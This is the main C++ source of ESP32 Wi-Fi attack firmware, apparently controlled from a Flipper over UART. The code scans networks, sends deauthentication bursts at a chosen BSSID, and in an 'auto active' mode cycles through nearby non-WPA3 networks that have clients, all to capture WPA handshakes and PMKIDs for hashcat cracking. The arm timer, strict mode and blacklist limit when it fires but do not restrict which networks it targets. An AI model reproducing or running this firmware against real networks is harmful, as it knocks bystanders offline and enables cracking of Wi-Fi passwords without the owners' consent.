#include <Arduino.h>
#include <strings.h>
#include <string.h>

#include <freertos/FreeRTOS.h>
#include <freertos/queue.h>

#include "ap_registry.h"
#include "base64.h"
#include "blacklist.h"
#include "config.h"
#include "deauth.h"
#include "frame_stream.h"
#include "mood.h"
#include "uart_protocol.h"
#include "wifi_scanner.h"

namespace {

// ---- Modes ----------------------------------------------------------------

enum class Mode : uint8_t {
    Idle,
    AutoPassive,
    AutoActive,
    ManualAttack,
};

const char* modeName(Mode m) {
    switch (m) {
        case Mode::Idle:          return "idle";
        case Mode::AutoPassive:   return "auto_passive";
        case Mode::AutoActive:    return "auto_active";
        case Mode::ManualAttack:  return "manual_attack";
    }
    return "idle";
}

// ---- Globals --------------------------------------------------------------

WifiScanner scanner;
ApRegistry registry;
Blacklist blacklist;
FrameStream frames;
DeauthModule deauth;
MoodEngine mood;
UartLink uart_link;

Mode mode_ = Mode::Idle;
bool strict_mode_ = PWNA_STRICT_DEFAULT != 0;
bool auto_hop_ = true;
uint8_t hop_channel_ = PWNA_CHANNEL_MIN;

bool armed_ = false;
uint32_t armed_until_ms_ = 0;

bool attack_active_ = false;
uint8_t attack_bssid_[6] = {};
uint32_t attack_sent_ = 0;
uint32_t attack_burst_ms_ = 0;
uint32_t auto_stop_at_ms_ = 0;
uint32_t auto_ap_started_ms_ = 0;
uint32_t auto_ap_timeout_ms_ = PWNA_AUTO_AP_TIMEOUT_MS;

size_t auto_active_idx_ = 0;

QueueHandle_t hs_queue_ = nullptr;
uint32_t hs_count_ = 0;
uint32_t pmkid_count_ = 0;

uint32_t last_hop_ms_ = 0;
uint32_t last_status_ms_ = 0;
uint32_t last_ap_report_ms_ = 0;

int8_t last_rssi_ = -100;

// ---- Helpers --------------------------------------------------------------

void macToStr(const uint8_t mac[6], char* out, size_t out_len) {
    snprintf(out, out_len, "%02x:%02x:%02x:%02x:%02x:%02x",
             mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
}

bool parseMac(const char* str, uint8_t out[6]) {
    unsigned int v[6];
    if (sscanf(str, "%x:%x:%x:%x:%x:%x",
               &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6) {
        return false;
    }
    for (int i = 0; i < 6; ++i) {
        out[i] = static_cast<uint8_t>(v[i]);
    }
    return true;
}

const char* findValue(const char* line, const char* key, char* out,
                      size_t out_len) {
    const size_t klen = strlen(key);
    const char* p = line;
    while ((p = strstr(p, key)) != nullptr) {
        if (p[klen] == '=') {
            const char* val = p + klen + 1;
            size_t i = 0;
            while (val[i] && val[i] != ' ' && i + 1 < out_len) {
                out[i] = val[i];
                ++i;
            }
            out[i] = '\0';
            return val;
        }
        ++p;
    }
    return nullptr;
}

void stopAttack(const char* reason) {
    if (!attack_active_) {
        return;
    }
    attack_active_ = false;
    auto_stop_at_ms_ = 0;
    auto_ap_started_ms_ = 0;
    mood.onAttackStop();
    char bssid[18] = {};
    macToStr(attack_bssid_, bssid, sizeof(bssid));
    uart_link.send("ATTACK state=off bssid=%s reason=%s sent=%lu",
                   bssid, reason,
                   static_cast<unsigned long>(attack_sent_));
    attack_sent_ = 0;
    memset(attack_bssid_, 0, 6);

    if (mode_ == Mode::Idle || mode_ == Mode::AutoPassive ||
        mode_ == Mode::AutoActive) {
        auto_hop_ = true;
    }
}

void stopAllAttacks(const char* reason) {
    stopAttack(reason);
    if (mode_ == Mode::AutoActive) {
        mode_ = Mode::AutoPassive;
        auto_hop_ = true;
    } else if (mode_ == Mode::ManualAttack) {
        mode_ = Mode::AutoPassive;
        auto_hop_ = true;
    }
}

// ---- Wi-Fi callbacks (from Wi-Fi task, no I/O) ----------------------------

void onAp(const ApInfo& ap) {
    if (blacklist.contains(ap.bssid)) {
        return;
    }
    registry.upsert(ap, millis());
}

void onClient(const uint8_t bssid[6], const uint8_t client[6]) {
    if (blacklist.contains(bssid)) {
        return;
    }
    registry.noteClient(bssid, client, millis());
}

void onFrame(const uint8_t* frame, uint16_t len, const WifiPacketInfo& info) {
    last_rssi_ = info.rssi;

    uint8_t bssid[6] = {};
    if (len >= 16) {
        const uint16_t fc = frame[0] | (frame[1] << 8);
        const bool to_ds = (fc & 0x0100) != 0;
        const bool from_ds = (fc & 0x0200) != 0;
        const bool is_data = ((fc >> 2) & 0x3) == 0x2;
        if (!is_data) {
            memcpy(bssid, frame + 16, 6);
        } else if (to_ds && !from_ds) {
            memcpy(bssid, frame + 4, 6);
        } else if (from_ds && !to_ds) {
            memcpy(bssid, frame + 10, 6);
        } else {
            memcpy(bssid, frame + 16, 6);
        }
    }

    if (blacklist.contains(bssid)) {
        return;
    }

    const uint16_t fc = frame[0] | (frame[1] << 8);
    const bool is_data = ((fc >> 2) & 0x3) == 0x2;

    if (is_data) {
        frames.enqueue(frame, len, info.channel, info.rssi);
    } else {
        if (registry.shouldForwardBeacon(bssid, millis())) {
            frames.enqueue(frame, len, info.channel, info.rssi);
        }
    }
}

// Track handshake progress per (bssid, sta) so `hs` counts complete
// captures (M1+M2 at minimum), not every repeated M1.
struct HsSession {
    uint8_t bssid[6];
    uint8_t sta[6];
    uint8_t msg_mask;  // bitmask of M1..M4 seen for this session
    bool pmkid_counted;
    uint32_t last_ms;
};
constexpr size_t kMaxHsSessions = 16;
HsSession hs_sessions_[kMaxHsSessions] = {};
size_t hs_session_count_ = 0;

void onHandshake(const HandshakeInfo& info) {
    if (blacklist.contains(info.bssid)) {
        return;
    }
    if (hs_queue_ != nullptr) {
        xQueueSend(hs_queue_, &info, 0);
    }
}

// ---- Process handshake events in main loop --------------------------------

static HsSession* findHsSessionLocked(const uint8_t bssid[6],
                                       const uint8_t sta[6]) {
    for (size_t i = 0; i < hs_session_count_; ++i) {
        if (memcmp(hs_sessions_[i].bssid, bssid, 6) == 0 &&
            memcmp(hs_sessions_[i].sta, sta, 6) == 0) {
            return &hs_sessions_[i];
        }
    }
    return nullptr;
}

static HsSession* allocHsSession() {
    if (hs_session_count_ < kMaxHsSessions) {
        return &hs_sessions_[hs_session_count_++];
    }
    // Evict oldest
    uint32_t oldest = UINT32_MAX;
    size_t idx = 0;
    for (size_t i = 0; i < kMaxHsSessions; ++i) {
        if (hs_sessions_[i].last_ms < oldest) {
            oldest = hs_sessions_[i].last_ms;
            idx = i;
        }
    }
    return &hs_sessions_[idx];
}

void processHandshakes() {
    if (hs_queue_ == nullptr) {
        return;
    }
    HandshakeInfo info = {};
    while (xQueueReceive(hs_queue_, &info, 0) == pdTRUE) {
        const uint32_t now = millis();

        HsSession* sess = findHsSessionLocked(info.bssid, info.station);
        if (sess == nullptr) {
            sess = allocHsSession();
            memcpy(sess->bssid, info.bssid, 6);
            memcpy(sess->sta, info.station, 6);
            sess->msg_mask = 0;
            sess->pmkid_counted = false;
            sess->last_ms = now;
        }

        const uint8_t bit = (info.message == 1) ? 1 : (info.message == 2) ? 2
                            : (info.message == 3)                         ? 4
                                                                           : 8;
        const bool first_m1 = (bit == 1 && (sess->msg_mask & 1) == 0);
        const bool first_m2 = (bit == 2 && (sess->msg_mask & 2) == 0);
        sess->msg_mask |= bit;
        sess->last_ms = now;

        // Mark the AP as captured/interesting so Auto Active moves on and
        // the beacon is forwarded to the PCAP.
        registry.markInteresting(info.bssid, info.channel, now);
        registry.markCaptured(info.bssid);

        if (attack_active_ && memcmp(attack_bssid_, info.bssid, 6) == 0) {
            if (mode_ == Mode::AutoActive && auto_stop_at_ms_ == 0) {
                // Stay on this channel a little longer so the remaining
                // 4-way frames (M2-M4) reach the PCAP before hopping.
                auto_stop_at_ms_ = now + 750;
            }
        }

        char bssid_s[18] = {};
        char sta_s[18] = {};
        macToStr(info.bssid, bssid_s, sizeof(bssid_s));
        macToStr(info.station, sta_s, sizeof(sta_s));

        if (info.pmkid) {
            // Count one PMKID per (bssid, sta) session.
            if (!sess->pmkid_counted) {
                sess->pmkid_counted = true;
                pmkid_count_++;
                mood.onPmkid();
                uart_link.send("PMKID bssid=%s ch=%u", bssid_s, info.channel);
            }
        } else if (first_m2 && !first_m1) {
            // First M2 after an M1 for this session => a complete-enough
            // handshake (M1+M2 is what hashcat needs). Count once.
            hs_count_++;
            mood.onHandshake();
            uart_link.send("HS bssid=%s sta=%s ch=%u msg=%u pmkid=0",
                           bssid_s, sta_s, info.channel, info.message);
        }
    }
}

// ---- ARM ------------------------------------------------------------------

void armCheck() {
    if (!armed_ || armed_until_ms_ == 0) {
        return;
    }
    const uint32_t now = millis();
    if (static_cast<int32_t>(now - armed_until_ms_) >= 0) {
        armed_ = false;
        armed_until_ms_ = 0;
        stopAllAttacks("arm_expired");
        deauth.setEnabled(false);
        uart_link.send("RSP ARM state=off");
    }
}

uint32_t armTtlRemaining() {
    if (!armed_ || armed_until_ms_ == 0) {
        return 0;
    }
    const uint32_t now = millis();
    if (now >= armed_until_ms_) {
        return 0;
    }
    return (armed_until_ms_ - now) / 1000;
}

// ---- Attack loop ----------------------------------------------------------

void attackLoop() {
    if (!attack_active_) {
        return;
    }
    const uint32_t now = millis();

    // Auto Active: don't spend more than 30s on one AP. Skip it for a while
    // and let autoActiveLoop pick the next one.
    if (mode_ == Mode::AutoActive && auto_stop_at_ms_ == 0 &&
        now - auto_ap_started_ms_ >= auto_ap_timeout_ms_) {
        registry.markAutoSkip(attack_bssid_, now + PWNA_AUTO_SKIP_MS);
        stopAttack("timeout");
        return;
    }

    if (now - attack_burst_ms_ < PWNA_DEAUTH_MIN_INTERVAL_MS) {
        return;
    }

    uint8_t clients[PWNA_DEAUTH_BURST][6];
    const size_t nc = registry.copyClients(attack_bssid_, clients,
                                           PWNA_DEAUTH_BURST);

    const uint16_t sent = deauth.sendBurst(attack_bssid_,
                                           nc > 0 ? clients : nullptr,
                                           nc);
    attack_burst_ms_ = now;
    if (sent > 0) {
        attack_sent_ += sent;
        mood.onDeauth();

        char bssid_s[18] = {};
        macToStr(attack_bssid_, bssid_s, sizeof(bssid_s));
        uart_link.send("ATTACK state=on bssid=%s ttl=%lu sent=%lu",
                       bssid_s,
                       static_cast<unsigned long>(armTtlRemaining()),
                       static_cast<unsigned long>(attack_sent_));
    }
}

// ---- Auto Active ----------------------------------------------------------

void autoActiveLoop() {
    if (mode_ != Mode::AutoActive || !armed_ || attack_active_) {
        return;
    }

    ApSnapshot snaps[PWNA_AP_TABLE_SIZE];
    const size_t nap = registry.snapshot(snaps, PWNA_AP_TABLE_SIZE);

    if (nap == 0) {
        return;
    }

    const uint32_t now = millis();

    for (size_t tries = 0; tries < nap; ++tries) {
        if (auto_active_idx_ >= nap) {
            auto_active_idx_ = 0;
        }
        const ApSnapshot& ap = snaps[auto_active_idx_];
        auto_active_idx_++;

        if (blacklist.contains(ap.bssid)) {
            continue;
        }
        if (ap.clients == 0) {
            continue;
        }
        if (ap.captured) {
            continue;
        }
        if (ap.auto_skip_until_ms != 0 &&
            static_cast<int32_t>(ap.auto_skip_until_ms - now) > 0) {
            continue;
        }
        if (wifiSecurityIsWpa3(ap.security)) {
            continue;
        }

        memcpy(attack_bssid_, ap.bssid, 6);
        attack_active_ = true;
        attack_sent_ = 0;
        attack_burst_ms_ = 0;
        auto_stop_at_ms_ = 0;
        auto_ap_started_ms_ = now;
        deauth.setEnabled(true);
        auto_hop_ = false;
        scanner.setChannel(ap.channel);
        registry.markInteresting(ap.bssid, ap.channel, now);

        char bssid_s[18] = {};
        macToStr(attack_bssid_, bssid_s, sizeof(bssid_s));
        uart_link.send("ATTACK state=on bssid=%s ttl=%lu sent=0",
                       bssid_s,
                       static_cast<unsigned long>(armTtlRemaining()));
        return;
    }
}

// ---- AP event reporting ---------------------------------------------------

void reportApEvents() {
    const uint32_t now = millis();
    if (now - last_ap_report_ms_ < PWNA_AP_REPORT_MS) {
        return;
    }
    last_ap_report_ms_ = now;

    ApSnapshot snaps[PWNA_AP_TABLE_SIZE];
    const size_t nap = registry.snapshot(snaps, PWNA_AP_TABLE_SIZE);

    for (size_t i = 0; i < nap; ++i) {
        const ApSnapshot& ap = snaps[i];
        if (blacklist.contains(ap.bssid)) {
            continue;
        }

        char bssid_s[18] = {};
        macToStr(ap.bssid, bssid_s, sizeof(bssid_s));

        char ssid_b64[PWNA_AP_NAME_MAX * 2] = {0};
        if (ap.ssid_len > 0) {
            base64Encode(reinterpret_cast<const uint8_t*>(ap.ssid),
                         ap.ssid_len, ssid_b64, sizeof(ssid_b64));
        }

        uart_link.send("AP bssid=%s ssid=%s ch=%u rssi=%d sec=%s clients=%u",
                       bssid_s, ssid_b64,
                       static_cast<unsigned>(ap.channel),
                       static_cast<int>(ap.rssi),
                       wifiSecurityName(ap.security),
                       static_cast<unsigned>(ap.clients));
    }
}

// ---- STATUS ---------------------------------------------------------------

void emitStatus() {
    uint8_t target_bssid[6] = {};
    bool has_target = false;
    if (attack_active_) {
        memcpy(target_bssid, attack_bssid_, 6);
        has_target = true;
    }

    char target_s[18] = "-";
    if (has_target) {
        macToStr(target_bssid, target_s, sizeof(target_s));
    }

    uart_link.send(
        "STATUS ch=%u scan=%u mode=%s strict=%u armed=%u arm_ttl=%lu "
        "target=%s aps=%u clients=%u hs=%lu pmkid=%lu deauths=%lu "
        "dropped=%lu oversize=%lu txq=%u rssi=%d mood=%s bl=%u "
        "data=%lu eapol=%lu mgmt=%lu dtx=%lu derr=%d derrs=%d fw=%s",
        static_cast<unsigned>(scanner.channel()),
        scanner.isRunning() ? 1 : 0,
        modeName(mode_),
        strict_mode_ ? 1 : 0,
        armed_ ? 1 : 0,
        static_cast<unsigned long>(armTtlRemaining()),
        target_s,
        static_cast<unsigned>(registry.count()),
        static_cast<unsigned>(registry.totalClients()),
        static_cast<unsigned long>(hs_count_),
        static_cast<unsigned long>(pmkid_count_),
        static_cast<unsigned long>(deauth.sentCount()),
        static_cast<unsigned long>(frames.droppedCount()),
        static_cast<unsigned long>(frames.oversizeCount()),
        static_cast<unsigned>(frames.queued()),
        static_cast<int>(last_rssi_),
        mood.name(),
        static_cast<unsigned>(blacklist.count()),
        static_cast<unsigned long>(scanner.dataCount()),
        static_cast<unsigned long>(scanner.eapolCount()),
        static_cast<unsigned long>(scanner.mgmtCount()),
        static_cast<unsigned long>(deauth.attemptsCount()),
        deauth.lastError(),
        deauth.lastStaError(),
        PWNA_FW_VERSION);
}

// ---- Command parsing ------------------------------------------------------

void handleCommand(char* line) {
    char* save = nullptr;
    char* verb = strtok_r(line, " ", &save);
    if (verb == nullptr) {
        return;
    }
    const char* rest = save != nullptr ? save : "";

    if (!strcasecmp(verb, "PING")) {
        uart_link.send("PONG");

    } else if (!strcasecmp(verb, "VERSION")) {
        uart_link.send("RDY fw=%s board=%s proto=1", PWNA_FW_VERSION,
                       PWNA_BOARD_NAME);

    } else if (!strcasecmp(verb, "STATUS")) {
        emitStatus();

    } else if (!strcasecmp(verb, "SCAN")) {
        char* sub = strtok_r(nullptr, " ", &save);
        if (sub == nullptr) {
            uart_link.send("ERR code=bad_arg");
        } else if (!strcasecmp(sub, "START")) {
            if (scanner.start()) {
                uart_link.send("RSP SCAN state=on");
            } else {
                uart_link.send("ERR code=wifi");
            }
        } else if (!strcasecmp(sub, "STOP")) {
            scanner.stop();
            stopAllAttacks("scan_stop");
            mode_ = Mode::Idle;
            deauth.setEnabled(false);
            armed_ = false;
            armed_until_ms_ = 0;
            uart_link.send("RSP SCAN state=off");
        } else {
            uart_link.send("ERR code=bad_arg");
        }

    } else if (!strcasecmp(verb, "CHANNEL")) {
        char* num_str = strtok_r(nullptr, " ", &save);
        if (num_str == nullptr) {
            uart_link.send("ERR code=bad_arg");
            return;
        }
        const long ch = strtol(num_str, nullptr, 10);
        if (ch < PWNA_CHANNEL_MIN || ch > PWNA_CHANNEL_MAX) {
            uart_link.send("ERR code=bad_arg");
        } else {
            auto_hop_ = false;
            scanner.setChannel(static_cast<uint8_t>(ch));
            hop_channel_ = static_cast<uint8_t>(ch);
            uart_link.send("RSP CHANNEL n=%ld", ch);
        }

    } else if (!strcasecmp(verb, "HOP")) {
        char* sub = strtok_r(nullptr, " ", &save);
        if (sub == nullptr) {
            uart_link.send("ERR code=bad_arg");
        } else if (!strcasecmp(sub, "ON")) {
            auto_hop_ = true;
            uart_link.send("RSP HOP state=on");
        } else if (!strcasecmp(sub, "OFF")) {
            auto_hop_ = false;
            uart_link.send("RSP HOP state=off");
        } else {
            uart_link.send("ERR code=bad_arg");
        }

    } else if (!strcasecmp(verb, "STRICT")) {
        char* sub = strtok_r(nullptr, " ", &save);
        if (sub == nullptr) {
            uart_link.send("ERR code=bad_arg");
        } else if (!strcasecmp(sub, "ON")) {
            strict_mode_ = true;
            armed_ = false;
            armed_until_ms_ = 0;
            deauth.setEnabled(false);
            stopAllAttacks("strict");
            uart_link.send("RSP STRICT state=on");
        } else if (!strcasecmp(sub, "OFF")) {
            strict_mode_ = false;
            uart_link.send("RSP STRICT state=off");
        } else {
            uart_link.send("ERR code=bad_arg");
        }

    } else if (!strcasecmp(verb, "ARM")) {
        if (strict_mode_) {
            uart_link.send("ERR code=strict");
            return;
        }
        char* sub = strtok_r(nullptr, " ", &save);
        if (sub == nullptr) {
            uart_link.send("ERR code=bad_arg");
            return;
        }
        long ttl = strtol(sub, nullptr, 10);
        if (ttl < PWNA_ARM_MIN) ttl = PWNA_ARM_MIN;
        if (ttl > PWNA_ARM_MAX) ttl = PWNA_ARM_MAX;
        armed_ = true;
        armed_until_ms_ = millis() + static_cast<uint32_t>(ttl) * 1000;
        uart_link.send("RSP ARM state=on ttl=%ld", ttl);

    } else if (!strcasecmp(verb, "DISARM")) {
        armed_ = false;
        armed_until_ms_ = 0;
        deauth.setEnabled(false);
        stopAllAttacks("disarm");
        uart_link.send("RSP ARM state=off");

    } else if (!strcasecmp(verb, "ATTACK")) {
        if (strict_mode_) {
            uart_link.send("ERR code=strict");
            return;
        }
        if (!armed_) {
            uart_link.send("ERR code=not_armed");
            return;
        }

        uint8_t bssid[6] = {};
        char bssid_str[24] = {};
        if (findValue(rest, "bssid", bssid_str, sizeof(bssid_str)) == nullptr ||
            !parseMac(bssid_str, bssid)) {
            uart_link.send("ERR code=bad_arg");
            return;
        }

        if (blacklist.contains(bssid)) {
            uart_link.send("ERR code=blacklisted");
            return;
        }

        ApSnapshot snap = {};
        if (!registry.get(bssid, &snap)) {
            uart_link.send("ERR code=not_found");
            return;
        }

        stopAttack("replaced");

        memcpy(attack_bssid_, bssid, 6);
        attack_active_ = true;
        attack_sent_ = 0;
        attack_burst_ms_ = 0;
        auto_stop_at_ms_ = 0;
        mode_ = Mode::ManualAttack;
        deauth.setEnabled(true);
        auto_hop_ = false;
        scanner.setChannel(snap.channel);
        registry.markInteresting(bssid, snap.channel, millis());

        char bssid_s[18] = {};
        macToStr(bssid, bssid_s, sizeof(bssid_s));
        const uint32_t ttl = armTtlRemaining();
        uart_link.send("RSP ATTACK state=on bssid=%s ttl=%lu",
                       bssid_s, static_cast<unsigned long>(ttl));
        uart_link.send("ATTACK state=on bssid=%s ttl=%lu sent=0",
                       bssid_s, static_cast<unsigned long>(ttl));

    } else if (!strcasecmp(verb, "STOP")) {
        stopAllAttacks("stopped");
        uart_link.send("RSP ATTACK state=off");

    } else if (!strcasecmp(verb, "AUTO")) {
        char* sub = strtok_r(nullptr, " ", &save);
        if (sub == nullptr) {
            uart_link.send("ERR code=bad_arg");
        } else if (!strcasecmp(sub, "OFF")) {
            stopAllAttacks("auto_off");
            mode_ = Mode::Idle;
            deauth.setEnabled(false);
            armed_ = false;
            armed_until_ms_ = 0;
            auto_hop_ = true;
            uart_link.send("RSP AUTO state=off");
        } else if (!strcasecmp(sub, "PASSIVE")) {
            stopAllAttacks("auto_passive");
            mode_ = Mode::AutoPassive;
            deauth.setEnabled(false);
            armed_ = false;
            armed_until_ms_ = 0;
            auto_hop_ = true;
            uart_link.send("RSP AUTO state=passive");
        } else if (!strcasecmp(sub, "TIMEOUT")) {
            char* val = strtok_r(nullptr, " ", &save);
            if (val == nullptr) {
                uart_link.send("ERR code=bad_arg");
            } else {
                long sec = strtol(val, nullptr, 10);
                if (sec < 5) sec = 5;
                if (sec > 300) sec = 300;
                auto_ap_timeout_ms_ = (uint32_t)sec * 1000UL;
                uart_link.send("RSP AUTO timeout=%ld", sec);
            }
        } else if (!strcasecmp(sub, "ACTIVE")) {
            if (strict_mode_) {
                uart_link.send("ERR code=strict");
                return;
            }
            if (!armed_) {
                uart_link.send("ERR code=not_armed");
                return;
            }
            stopAllAttacks("auto_active");
            mode_ = Mode::AutoActive;
            deauth.setEnabled(true);
            auto_active_idx_ = 0;
            uart_link.send("RSP AUTO state=active");
        } else {
            uart_link.send("ERR code=bad_arg");
        }

    } else if (!strcasecmp(verb, "BL")) {
        char* sub = strtok_r(nullptr, " ", &save);
        if (sub == nullptr) {
            uart_link.send("ERR code=bad_arg");
        } else if (!strcasecmp(sub, "CLEAR")) {
            blacklist.clear();
            uart_link.send("RSP BL count=0");
        } else if (!strcasecmp(sub, "LIST")) {
            const size_t n = blacklist.count();
            uint8_t mac[6];
            for (size_t i = 0; i < n; ++i) {
                if (blacklist.at(i, mac)) {
                    char s[18] = {};
                    macToStr(mac, s, sizeof(s));
                    uart_link.send("BL item=%s", s);
                }
            }
            uart_link.send("RSP BL count=%u", static_cast<unsigned>(n));
        } else if (!strcasecmp(sub, "ADD")) {
            char bssid_str[24] = {};
            uint8_t bssid[6] = {};
            if (save == nullptr ||
                findValue(save, "bssid", bssid_str, sizeof(bssid_str)) == nullptr ||
                !parseMac(bssid_str, bssid)) {
                uart_link.send("ERR code=bad_arg");
                return;
            }
            blacklist.add(bssid);
            registry.remove(bssid);
            if (attack_active_ && memcmp(attack_bssid_, bssid, 6) == 0) {
                stopAllAttacks("blacklisted");
            }
            uart_link.send("RSP BL state=on count=%u",
                           static_cast<unsigned>(blacklist.count()));
        } else if (!strcasecmp(sub, "DEL")) {
            char bssid_str[24] = {};
            if (save == nullptr ||
                findValue(save, "bssid", bssid_str, sizeof(bssid_str)) == nullptr) {
                uart_link.send("ERR code=bad_arg");
                return;
            }
            uint8_t bssid[6];
            if (!parseMac(bssid_str, bssid)) {
                uart_link.send("ERR code=bad_arg");
                return;
            }
            blacklist.remove(bssid);
            uart_link.send("RSP BL state=off count=%u",
                           static_cast<unsigned>(blacklist.count()));
        } else {
            uart_link.send("ERR code=bad_arg");
        }

    } else if (!strcasecmp(verb, "MOOD")) {
        uart_link.send("MOOD name=%s", mood.name());

    } else {
        uart_link.send("ERR code=unknown_verb");
    }
}

}  // namespace

void setup() {
    // UART0 is shared with the USB-UART bridge on WROOM-32. For operation,
    // disconnect USB and let the Flipper own GPIO1/GPIO3.
#if PWNA_UART_USE_UART0
    uart_link.begin(Serial, PWNA_UART_BAUD);
#else
    Serial.begin(115200);
    uart_link.begin(Serial1, PWNA_UART_BAUD);
#endif

    registry.begin();
    blacklist.begin();
    frames.begin(&uart_link);
    deauth.begin();

    hs_queue_ = xQueueCreate(PWNA_HS_QUEUE_DEPTH, sizeof(HandshakeInfo));

    scanner.setApCallback(onAp);
    scanner.setClientCallback(onClient);
    scanner.setFrameCallback(onFrame);
    scanner.setHandshakeCallback(onHandshake);

    if (!scanner.begin()) {
        uart_link.send("ERR code=wifi");
    }

    uart_link.send("RDY fw=%s board=%s proto=1", PWNA_FW_VERSION, PWNA_BOARD_NAME);
}

void loop() {
    char line[PWNA_LINE_MAX];
    while (uart_link.readLine(line, sizeof(line))) {
        handleCommand(line);
    }

    processHandshakes();

    if (auto_stop_at_ms_ != 0 &&
        static_cast<int32_t>(millis() - auto_stop_at_ms_) >= 0) {
        auto_stop_at_ms_ = 0;
        stopAttack("captured");
    }

    const uint32_t now = millis();

    armCheck();

    if (scanner.isRunning() && auto_hop_ &&
        now - last_hop_ms_ >= PWNA_CHANNEL_HOP_MS) {
        hop_channel_++;
        if (hop_channel_ > PWNA_CHANNEL_MAX) {
            hop_channel_ = PWNA_CHANNEL_MIN;
        }
        scanner.setChannel(hop_channel_);
        last_hop_ms_ = now;
    }

    attackLoop();
    autoActiveLoop();
    reportApEvents();

    if (now - last_status_ms_ >= PWNA_STATUS_INTERVAL_MS) {
        emitStatus();
        last_status_ms_ = now;
    }

    static uint32_t last_prune_ms = 0;
    if (now - last_prune_ms >= 10000) {
        registry.prune(now);
        last_prune_ms = now;
    }

    mood.tick(now, scanner.isRunning());
    delay(2);
}
